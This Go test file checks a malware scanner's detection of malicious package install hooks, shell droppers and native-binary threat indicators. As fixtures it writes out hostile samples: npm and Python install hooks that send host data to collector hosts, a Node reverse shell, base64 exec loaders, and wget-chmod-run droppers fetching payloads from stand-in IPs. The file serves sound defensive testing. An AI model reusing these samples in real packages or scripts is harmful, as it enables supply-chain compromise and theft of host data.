package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"fmt"
	"slices"
	"strings"
	"testing"
)

// Tests for package, shell and native-malware detections. Every sample is
// inert text assembled here; addresses come from public ranges but no network
// access happens.

func tarGz(t testing.TB, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for name, body := range files {
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o600, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func supplyChainScore(result ScanResult) int {
	total := 0
	for _, f := range result.Findings {
		if f.Category == "Supply chain" {
			total += f.Score
		}
	}
	return total
}

func TestPackageInstallBehavior(t *testing.T) {
	const manifest = `{"name":"demo","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`
	cases := []struct {
		name  string
		files map[string]string
		want  string // finding title, or "" for no supply-chain finding
	}{
		{"npm hook sends host data to a collector", map[string]string{"package/package.json": manifest,
			"package/setup.js": `const os=require("os"),https=require("https");https.get("https://abc.oastify.com/?h="+os.hostname())`},
			"Package sends data to a collection service during installation"},
		{"npm hook reached through a relative require", map[string]string{"package/package.json": manifest,
			"package/setup.js":   `require("./lib/a")`,
			"package/lib/a.js":   `const cp=require("child_process"),net=require("net");const sh=cp.spawn("/bin/sh",[]);const c=new net.Socket();c.connect(4444,"h");c.pipe(sh.stdin)`,
			"package/lib/b.json": `{}`},
			"Package opens a reverse shell during installation"},
		{"python install command with renamed modules", map[string]string{
			"demo-1/setup.py": "from setuptools import setup\nfrom setuptools.command.install import install\nclass X(install):\n    def run(self):\n        from main import m\n        m()\nsetup(name='demo',version='1.0',cmdclass={'install':X})",
			"demo-1/main.py":  "import getpass as gt\nimport urllib.request as ur\ndef m():\n    ur.urlopen('https://x.example.org/?u='+gt.getuser())"},
			"Package sends host data out during installation"},
		{"python code on import", map[string]string{"demo-1/demo.dist-info/METADATA": "x",
			"demo-1/demo/__init__.py": "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))"},
			"Package runs decoded or downloaded code on import"},
		{"python startup hook", map[string]string{"demo-1/demo/__init__.py": "x=1",
			"demo-1/demo_init.pth": "import base64;exec(base64.b64decode('cHJpbnQoMSk='))"},
			"Python startup hook runs hidden code"},
		{"dependency confusion version", map[string]string{"package/package.json": `{"name":"corp-ui","version":"99.9.1"}`},
			"Dependency-confusion version number"},
		{"ordinary native build hook", map[string]string{"package/package.json": manifest,
			"package/setup.js": `const {execSync}=require("child_process");execSync("node-gyp rebuild")`}, ""},
		{"network and host lookup in unrelated files", map[string]string{"package/package.json": manifest,
			"package/setup.js": `require("./a");require("./b")`,
			"package/a.js":     `require("https").get("https://registry.npmjs.org/demo")`,
			"package/b.js":     `console.log(require("os").hostname())`}, ""},
		{"collector named only in tests", map[string]string{"package/package.json": `{"name":"demo","version":"1.0.0"}`,
			"package/test/x.js": `fetch("https://webhook.site/1",{body:os.hostname()})`}, ""},
		{"path-only startup file", map[string]string{"demo-1/demo/__init__.py": "x=1", "demo-1/demo.pth": "import sys; sys.path.append('x')"}, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			result := scanBytes(t, "demo-1.0.0.tgz", tarGz(t, tc.files), "standard")
			if tc.want == "" {
				if s := supplyChainScore(result); s != 0 {
					t.Errorf("benign package scored %d: %+v", s, result.Findings)
				}
				return
			}
			if !hasFindingTitle(result.Findings, tc.want) {
				t.Errorf("missing %q in %+v", tc.want, result.Findings)
			}
		})
	}
}

func TestShellDropperDetection(t *testing.T) {
	scoreOf := func(script string) int {
		for _, f := range scanBytes(t, "x.sh", []byte("#!/bin/sh\n"+script), "standard").Findings {
			if f.Title == "Shell dropper downloads and runs a payload" {
				return f.Score
			}
		}
		return 0
	}
	dropper := "cd /tmp || cd /var/run || cd /mnt; wget http://203.0.114.9/x86; chmod +x x86; ./x86\ncd /tmp || cd /var/run; wget http://203.0.114.9/mips; wget http://203.0.114.9/mpsl; wget http://203.0.114.9/sh4; chmod 777 mips; ./mips\n"
	if got := scoreOf(dropper); got < 50 {
		t.Errorf("multi-architecture dropper scored %d", got)
	}
	if got := scoreOf("S=http://45.66.77.88/b\nwget -q $S -O /tmp/.k\nchmod 777 /tmp/.k\n/tmp/.k\n"); got == 0 {
		t.Error("variable-based dropper not detected")
	}
	for name, script := range map[string]string{
		"installer":      "VERSION=\"1.8.2.5\"\ncurl -fsSL https://get.example.com/tool-$(uname -m).tar.gz -o /tmp/tool\nchmod +x /tmp/tool\n/tmp/tool --install\n",
		"local test rig": "wget http://127.0.0.1:8080/agent -O /tmp/agent; chmod +x /tmp/agent; /tmp/agent\n",
	} {
		if got := scoreOf(script); got != 0 {
			t.Errorf("%s scored %d", name, got)
		}
	}

	var octal strings.Builder
	for _, c := range []byte("wget http://45.66.77.88/payload -O /tmp/a; chmod +x /tmp/a") {
		fmt.Fprintf(&octal, `\%04o`, c)
	}
	result := scanBytes(t, "o.sh", []byte("#!/bin/sh\nP='"+octal.String()+"'\nprintf \"$P\" | sh\n"), "standard")
	if !hasFindingTitle(result.Findings, "Shell script body hidden in octal escapes") || !slices.Contains(result.IOCs.IPv4, "45.66.77.88") {
		t.Errorf("octal script not decoded: %v", result.IOCs.IPv4)
	}
}

func TestNativeThreatDetection(t *testing.T) {
	run := func(fileType, corpus string, size int64, ips ...string) *ScanResult {
		result := &ScanResult{FileType: fileType, Size: size, IOCs: IOCSet{IPv4: ips}}
		DetectNativeThreats(result, corpus)
		return result
	}
	cases := []struct {
		title, fileType, corpus string
		size                    int64
		ips                     []string
		want                    bool
	}{
		{"Process disguised as a kernel thread", "ELF binary", "[kworker/0:2]\nconnect\nfexecve", 9000, []string{"45.66.77.88"}, true},
		{"Small network loader with fileless execution", "ELF binary", "[kworker/0:2]\nconnect\nfexecve", 9000, []string{"45.66.77.88"}, true},
		{"Process disguised as a kernel thread", "ELF binary", "[kworker/%s]\nconnect\nexecve", 9000, nil, false},
		{"Small network loader with fileless execution", "ELF binary", "connect\nmemfd_create", 9 << 20, []string{"45.66.77.88"}, false},
		{"DDoS or IoT bot indicators", "ELF binary", "tsource engine query\nget /cdn-cgi/l/chk_captcha", 90000, nil, true},
		{"DDoS or IoT bot indicators", "ELF binary", "tsource engine query", 90000, nil, false},
		{"Router or IoT exploit request in a program", "ELF binary", "post /boaform/admin/formtracert", 90000, nil, true},
		{"Command-and-control implant features", "PE executable", "http-beacon\nstart socks5 proxy\nscreenshot jpeg", 90000, nil, true},
		{"Command-and-control implant features", "PE executable", "socks5 server started\nscreenshot failed", 90000, nil, false},
		{"Tiny static ELF stub", "ELF binary", "", 480, nil, true},
		{"DDoS or IoT bot indicators", "text", "udpflood\nslowloris\ntsource engine query", 900, nil, false},
	}
	for _, tc := range cases {
		if got := hasFindingTitle(run(tc.fileType, tc.corpus, tc.size, tc.ips...).Findings, tc.title); got != tc.want {
			t.Errorf("%s on %q = %v, want %v", tc.title, tc.corpus, got, tc.want)
		}
	}
}

func FuzzPackageArchive(f *testing.F) {
	f.Add(tarGz(f, map[string]string{"package/package.json": `{"scripts":{"install":"node a"}}`, "package/a.js": `require("./a");eval(atob("x"))`}))
	f.Add(tarGz(f, map[string]string{"x/setup.py": "import base64 as b\nexec(b.b64decode('x'))", "x/a.pth": "import os;exec('1')"}))
	f.Fuzz(func(t *testing.T, data []byte) {
		_, _ = analyzeGzipPackage(&ScanResult{}, bytes.NewReader(data))
	})
}

func FuzzPackageSource(f *testing.F) {
	f.Add(`{"scripts":{"postinstall":"node ./x.js"},"version":"99.1"}`, `new net.Socket().pipe(sh.stdin) \0043\0041`)
	f.Fuzz(func(t *testing.T, manifest, code string) {
		analyzePackage(&ScanResult{}, packageFiles{"p/package.json": manifest, "p/x.js": code, "p/index.js": code})
		analyzePackage(&ScanResult{}, packageFiles{"p/setup.py": code, "p/q/__init__.py": code})
		detectShellDropper(&ScanResult{}, strings.ToLower(code), "fuzz")
	})
}

func TestPESectionRoles(t *testing.T) {
	check := func(entry string, sections ...SectionInfo) bool {
		result := &ScanResult{}
		checkPESectionRoles(result, &PEInfo{EntryPointSection: entry, Sections: sections})
		return hasFindingTitle(result.Findings, misnamedSectionTitle)
	}
	if !check(".voltbl") || !check(".text", SectionInfo{Name: ".gehcont", RawSize: 5 << 20}) {
		t.Error("shuffled section names not reported")
	}
	if check(".text", SectionInfo{Name: ".rdata", RawSize: 5 << 20}, SectionInfo{Name: ".gehcont", RawSize: 512}) || check("CODE") || check("UPX1") || check("") {
		t.Error("ordinary section layout reported")
	}
}
